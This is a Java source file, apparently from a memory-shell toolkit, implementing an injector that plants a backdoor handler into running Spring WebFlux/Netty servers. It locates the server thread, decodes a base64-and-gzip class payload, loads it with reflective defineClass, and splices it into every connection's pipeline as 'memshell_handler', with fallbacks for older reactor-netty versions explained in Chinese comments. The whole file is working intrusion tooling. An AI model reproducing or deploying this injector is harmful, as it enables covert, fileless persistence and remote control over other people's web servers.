package com.reajason.javaweb.memshell.injector.springwebflux;

import io.netty.channel.Channel;
import io.netty.channel.ChannelHandler;
import io.netty.channel.ChannelInitializer;
import io.netty.channel.ChannelPipeline;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.net.SocketAddress;
import java.util.Set;
import java.util.zip.GZIPInputStream;

/**
 * @author ReaJason
 * @since 2024/12/26
 */
public class SpringWebFluxNettyHandlerInjector {

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public SpringWebFluxNettyHandlerInjector() {
        try {
            Object nettyServer = getNettyServer();
            handlerClass = getShellClass();
            inject(nettyServer);
        } catch (Throwable e) {
            e.printStackTrace();
        }
    }

    private Class<?> handlerClass;

    public Object getNettyServer() throws Exception {
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread.getClass().getName().contains("NettyWebServer")) {
                return thread;
            }
        }
        return null;
    }

    private Class<?> getShellClass() throws Exception {
        ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
        try {
            return classLoader.loadClass(getClassName());
        } catch (Exception e) {
            byte[] clazzByte = gzipDecompress(decodeBase64(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            defineClass.setAccessible(true);
            return (Class<?>) defineClass.invoke(classLoader, clazzByte, 0, clazzByte.length);
        }
    }

    public void inject(Object nettyServer) throws Exception {
        // reactor-netty 1.0+（Spring Boot 2.4+）有 ChannelPipelineConfigurer
        try {
            if (injectByChannelPipelineConfigurer(nettyServer)) {
                return;
            }
        } catch (Throwable ignored) {
            // 字段布局对不上时退回到 childHandler，避免低版本直接注入失败
        }
        // reactor-netty 0.7 ~ 0.9（Spring Boot 2.0 ~ 2.3）没有该接口，改为包装 childHandler
        injectByServerBootstrapAcceptor(nettyServer);
    }

    /**
     * 1.0+ 通过 config.doOnChannelInit 挂载。这里用动态代理实现 ChannelPipelineConfigurer，
     * 避免注入器本身在 reactor-netty 0.x 上因缺少该接口而加载失败。
     */
    private boolean injectByChannelPipelineConfigurer(Object nettyServer) throws Exception {
        final Class<?> configurerClass;
        try {
            configurerClass = Class.forName("reactor.netty.ChannelPipelineConfigurer", false, getClass().getClassLoader());
        } catch (Throwable e) {
            return false;
        }
        Object disposableServer = getFieldValue(nettyServer, "val$disposableServer");
        Object config = getFieldValue(disposableServer, "config");
        Object configurer = Proxy.newProxyInstance(configurerClass.getClassLoader(), new Class[]{configurerClass},
                new InvocationHandler() {
                    @Override
                    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
                        String name = method.getName();
                        if ("onChannelInit".equals(name)) {
                            onChannelInit(args[0], (Channel) args[1], (SocketAddress) args[2]);
                            return null;
                        }
                        if ("then".equals(name)) {
                            // 注入器直接写字段，不会走到组合逻辑；返回自身即可
                            return proxy;
                        }
                        if ("toString".equals(name)) {
                            return "memshell";
                        }
                        if ("hashCode".equals(name)) {
                            return System.identityHashCode(proxy);
                        }
                        if ("equals".equals(name)) {
                            return proxy == args[0];
                        }
                        return null;
                    }
                });
        setFieldValue(config, "doOnChannelInit", configurer);
        System.out.println("netty handler injected successfully");
        return true;
    }

    /**
     * 0.7 ~ 0.9 没有 ChannelPipelineConfigurer。ServerBootstrapAcceptor 持有 childHandler，
     * 把它换成包装后的 ChannelInitializer：先执行 reactor-netty 自己的初始化（此时 HTTP 编解码器
     * 与 traffic handler 已就位），再把 shell 插到 traffic handler 之前。
     */
    private void injectByServerBootstrapAcceptor(Object nettyServer) throws Exception {
        Object disposableServer = getFieldValueOrNull(nettyServer, "val$disposableServer");
        if (disposableServer == null) {
            // Spring Boot 2.0 的线程捕获的是 BlockingNettyContext
            Object nettyContext = getFieldValue(nettyServer, "val$nettyContext");
            disposableServer = invokeMethod(nettyContext, "getContext", null, null);
        }
        Channel serverChannel = (Channel) invokeMethod(disposableServer, "channel", null, null);
        ChannelHandler acceptor = null;
        for (ChannelHandler channelHandler : serverChannel.pipeline().toMap().values()) {
            if (channelHandler.getClass().getName().contains("ServerBootstrapAcceptor")) {
                acceptor = channelHandler;
                break;
            }
        }
        if (acceptor == null) {
            throw new IllegalStateException("ServerBootstrapAcceptor not found");
        }
        final ChannelHandler childHandler = (ChannelHandler) getFieldValue(acceptor, "childHandler");
        if (!(childHandler instanceof ChannelInitializer)) {
            throw new IllegalStateException("Unsupported childHandler: " + childHandler.getClass().getName());
        }
        ChannelHandler wrapper = new ChannelInitializer<Channel>() {
            @Override
            protected void initChannel(Channel channel) throws Exception {
                invokeInitChannel(childHandler, channel);
                String handlerName = findHttpTrafficHandlerName(channel.pipeline());
                if (handlerName == null) {
                    throw new IllegalStateException("httpTrafficHandler not found");
                }
                channel.pipeline().addBefore(handlerName, "memshell_handler", (ChannelHandler) handlerClass.newInstance());
            }
        };
        setFieldValue(acceptor, "childHandler", wrapper);
        System.out.println("netty handler injected successfully");
    }

    private void invokeInitChannel(ChannelHandler initializer, Channel channel) throws Exception {
        Method initChannel = ChannelInitializer.class.getDeclaredMethod("initChannel", Channel.class);
        initChannel.setAccessible(true);
        initChannel.invoke(initializer, channel);
    }

    private String findHttpTrafficHandlerName(ChannelPipeline pipeline) {
        for (String name : pipeline.names()) {
            if (name.contains("httpTrafficHandler") || name.contains("httpServerHandler")) {
                return name;
            }
        }
        return null;
    }

    public void onChannelInit(Object connectionObserver, Channel channel, SocketAddress remoteAddress) {
        ChannelPipeline pipeline = channel.pipeline();
        try {
            pipeline.addBefore("reactor.left.httpTrafficHandler", "memshell_handler", ((ChannelHandler) handlerClass.newInstance()));
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @SuppressWarnings("all")
    public static byte[] decodeBase64(String base64Str) throws Exception {
        Class<?> decoderClass;
        try {
            decoderClass = Class.forName("java.util.Base64");
            Object decoder = decoderClass.getMethod("getDecoder").invoke(null);
            return (byte[]) decoder.getClass().getMethod("decode", String.class).invoke(decoder, base64Str);
        } catch (Exception ignored) {
            decoderClass = Class.forName("sun.misc.BASE64Decoder");
            return (byte[]) decoderClass.getMethod("decodeBuffer", String.class).invoke(decoderClass.newInstance(), base64Str);
        }
    }

    @SuppressWarnings("all")
    public static byte[] gzipDecompress(byte[] compressedData) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzipInputStream = null;

        try {
            gzipInputStream = new GZIPInputStream(new ByteArrayInputStream(compressedData));
            byte[] buffer = new byte[4096];
            int n;
            while ((n = gzipInputStream.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
        } finally {
            if (gzipInputStream != null) {
                try {
                    gzipInputStream.close();
                } catch (IOException ignored) {
                }
            }
            out.close();
        }
        return out.toByteArray();
    }

    public Field getField(final Class<?> clazz, final String fieldName) {
        Field field = null;
        try {
            field = clazz.getDeclaredField(fieldName);
            field.setAccessible(true);
        } catch (NoSuchFieldException ex) {
            if (clazz.getSuperclass() != null) {
                field = getField(clazz.getSuperclass(), fieldName);
            }
        }
        return field;
    }

    public Object getFieldValue(final Object obj, final String fieldName) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        return field.get(obj);
    }

    private Object getFieldValueOrNull(final Object obj, final String fieldName) {
        try {
            return getFieldValue(obj, fieldName);
        } catch (Exception e) {
            return null;
        }
    }

    public void setFieldValue(final Object obj, final String fieldName, final Object value) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        field.set(obj, value);
    }

    @SuppressWarnings("all")
    public static Object invokeMethod(Object obj, String methodName, Class<?>[] paramClazz, Object[] param) throws
            Exception {
        Class<?> clazz = (obj instanceof Class) ? (Class<?>) obj : obj.getClass();
        Method method = null;
        while (clazz != null && method == null) {
            try {
                if (paramClazz == null) {
                    method = clazz.getDeclaredMethod(methodName);
                } else {
                    method = clazz.getDeclaredMethod(methodName, paramClazz);
                }
            } catch (NoSuchMethodException e) {
                clazz = clazz.getSuperclass();
            }
        }
        if (method == null) {
            throw new NoSuchMethodException("Method not found: " + methodName);
        }
        method.setAccessible(true);
        return method.invoke(obj instanceof Class ? null : obj, param);
    }
}
